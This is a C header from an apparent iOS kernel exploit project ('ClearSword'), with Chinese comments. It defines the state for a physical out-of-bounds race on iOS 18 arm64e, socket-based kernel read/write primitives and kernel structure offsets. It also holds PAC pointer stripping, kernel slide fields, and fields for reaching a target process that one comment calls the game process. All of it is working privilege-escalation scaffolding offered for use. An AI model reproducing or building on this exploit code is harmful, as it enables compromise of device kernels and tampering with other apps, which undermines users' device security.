#ifndef common_h
#define common_h

#include <IOSurface/IOSurfaceRef.h>
#include <mach/mach.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <sys/syslimits.h>
#include <sys/uio.h>

/* 同时写 stderr 和 /Documents/ClearSword_run.log，屏幕看不全时直接取文件 */
void ds_log_emit(const char *tag, const char *fmt, ...) __attribute__((format(printf, 2, 3)));
void ds_log_open_file(void);
/* OOB 竞态期间关掉文件写盘，恢复原有 syscall 时序 */
void ds_log_file_set(int on);
const char *ds_log_path(void);

#define LOG(fmt, ...) ds_log_emit("[i] ", fmt, ##__VA_ARGS__)
#define LOG_ERR(fmt, ...) ds_log_emit("[err] ", fmt, ##__VA_ARGS__)
// 新前缀，与本项目历史输出区分
#define LOG_K(fmt, ...) ds_log_emit("[krw] ", fmt, ##__VA_ARGS__)

#define DEBUG 1
#ifdef DEBUG
#define LOG_DEBUG(fmt, ...) ds_log_emit("[debug] ", fmt, ##__VA_ARGS__)
#else
#define LOG_DEBUG(fmt, ...) do { } while (0)
#endif

#define TARGET_FILE_SIZE 0x8000
#define MAX_OPEN_FDS 10240
#define MAX_SOCKETS_COUNT 0x5800
#define MAX_LOCKED_SURFACES 8
#define OS_VERSION_AT_LEAST(major, minor) (g_offsets.ios_major_version > (major) || (g_offsets.ios_major_version == (major) && g_offsets.ios_minor_version >= (minor)))

kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t* address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset,
                          boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);
kern_return_t mach_vm_allocate(vm_map_t target, mach_vm_address_t* address, mach_vm_size_t size, int flags);
kern_return_t mach_vm_deallocate(vm_map_t target, mach_vm_address_t address, mach_vm_size_t size);

/* ============================================================
 * KERNEL-RW FAULT FLAG
 * 任何 KRW 原语失败都置位，调用方检查后走降级/退出，绝不死循环。
 * ============================================================ */
extern _Atomic int g_krw_dead;
extern _Atomic int g_krw_last_errno;

#define KRW_ALIVE() (atomic_load_explicit(&g_krw_dead, memory_order_relaxed) == 0)
#define KRW_FAIL(errn) do { \
    atomic_store_explicit(&g_krw_last_errno, (errn), memory_order_relaxed); \
    atomic_store_explicit(&g_krw_dead, 1, memory_order_release); \
} while (0)

/*
 * arm64e 内核指针的 PAC 剥离。
 * 未签名指针高 16 位是 0xFFFF / 0xFFFE；否则高 16 位是签名，需要还原。
 * 例：0xf4efffdc03e1b880 → 0xffffffdc03e1b880
 */
static inline uint64_t ds_xpaci(uint64_t p) {
    if (p == 0) {
        return 0;
    }
    /*
     * BUILD 32：iOS 18 / arm64e 的 VA 是 47 位（t1sz_boot = 0x11），
     * 所以 PAC 签名占的是 bits 63..47，地址只有低 47 位。
     *
     * 旧写法（48 位 VA）：
     *   (p & 0x0000FFFFFFFFFFFF) | 0xFFFF000000000000
     * 会把签名里的 bit47 当成地址位保留下来，解出 0xffff7f... 这种非法指针
     * （真机实测 task->map：raw 0x94ff7fdc075204f0 -> 旧公式 0xffff7fdc075204f0，
     *   正确结果应该是 0xffffffdc075204f0）。proc/task 那些指针只是 bit47 恰好为 1
     * 才碰巧算对，所以这个坑一直没暴露。
     */
    return (p & 0x00007FFFFFFFFFFFULL) | 0xFFFF800000000000ULL;
}

typedef struct free_thread_shared {
    _Atomic uint64_t free_thread_start;
    _Atomic uint64_t free_target_sync;
    _Atomic uint64_t free_target_size_sync;
    _Atomic uint64_t target_object_sync;
    _Atomic uint64_t target_object_offset_sync;
    _Atomic uint64_t go_sync;
    _Atomic uint64_t race_sync;
    /* 新增：物理 OOB 阶段状态，供主线程轮询后决定是否降级 */
    _Atomic uint64_t fail_count;
    _Atomic uint64_t last_kr;
    /*
     * BUILD 52：give_up 从「进程级死刑」降级为「轮次级信号」。
     *   原语义：一旦置 1，physical_oob_read_mo / physical_oob_write_mo
     *   入口就直接 return KERN_FAILURE 且永不复位 —— free 线程一次抖动
     *   （连续 3 次 mach_vm_map 失败）就把整条链路废掉，而且不打任何日志。
     *   新语义：仍然会置位，但 free 线程不再因此退出，pe_v1 每轮开始前由
     *   physical_oob_gate_reset() 清零，最坏只废掉一轮。
     */
    _Atomic int give_up;      /* 1 = 本轮不再尝试 mach_vm_map（可被 reset 清零） */
    _Atomic int free_ready;   /* 1 = free 线程已进入主循环（诊断用） */
} free_thread_shared_t;

typedef struct mlock_surfaces {
    mach_vm_address_t address;
    IOSurfaceRef surface;
} mlock_surfaces_t;

typedef struct offsets {
    uint32_t ios_major_version;
    uint32_t ios_minor_version;
    uint64_t inpcb_icmp6filt;
    uint64_t inpcb_inp_socket;
    uint64_t socket_so_count;
    uint64_t socket_so_background_thread;
    uint64_t thread_t_ro;
    uint64_t thread_ro_proc;
    uint64_t proc_p_ro;
    uint64_t proc_ro_task;
    uint64_t task_map;
    uint64_t map_pmap;
    /* 新增：进程链表相关（默认值见 utils.c，可被运行时探测覆盖） */
    uint64_t proc_p_list;   /* LIST_ENTRY(proc) p_list，XNU 里通常在 0x00 */
    uint64_t proc_p_pid;    /* pid_t p_pid */
    uint64_t proc_p_name;   /* char p_comm[] */
    uint64_t proc_p_task;   /* task_t p_task（或经 p_ro->task） */
} offsets_t;
extern offsets_t g_offsets;

typedef struct pe_context {
    offsets_t offsets;

    char device_machine[256];
    char* executable_name;
    char read_file_path[PATH_MAX];
    char write_file_path[PATH_MAX];

    size_t target_file_size;
    uint64_t oob_offset;
    uint64_t oob_size;
    uint64_t n_of_oob_pages;

    mach_vm_address_t pc_address;
    mach_vm_size_t pc_size;
    mach_port_t pc_object;
    mach_vm_address_t free_target;
    mach_vm_size_t free_target_size;

    int write_fd;
    int read_fd;

    uint64_t random_marker;
    uint64_t wired_page_marker;

    free_thread_shared_t* shared;
    pthread_t free_thread;
    bool free_thread_started;

    struct iovec iov;
    uint64_t highiest_success_idx;
    uint64_t success_read_count;

    int control_socket;
    int rw_socket;
    uint64_t control_socket_pcb;
    uint64_t rw_socket_pcb;

    uint8_t control_data[0x20];
    uint8_t early_kwrite64_write_buf[0x20];
    uint8_t kwrite_length_buffer[0x20];

    uint8_t* default_file_content;
    uint8_t* getsockopt_read_data;

    bool is_a18_devices;
    uint64_t kernel_base;
    uint64_t kernel_slide;

    mach_port_t socket_ports[MAX_SOCKETS_COUNT];
    uint64_t socket_pcb_ids[MAX_SOCKETS_COUNT];
    size_t socket_ports_count;

    mlock_surfaces_t mlock_surfaces[MAX_LOCKED_SURFACES];
    size_t mlock_surfaces_count;

    /* ===== 新增：阶段状态 ===== */
    int oob_attempts;          /* 物理 OOB 已尝试轮数 */
    int oob_max_attempts;      /* 上限，默认 3 */
    bool krw_ready;            /* socket KRW 是否已建立（此后不再依赖竞态） */
    uint64_t self_proc;
    uint64_t self_task;
    uint64_t target_proc;      /* 游戏进程 proc */
    uint64_t target_task;      /* 游戏进程 task */
} pe_context_t;
extern pe_context_t g_ctx;

#endif /* common_h */
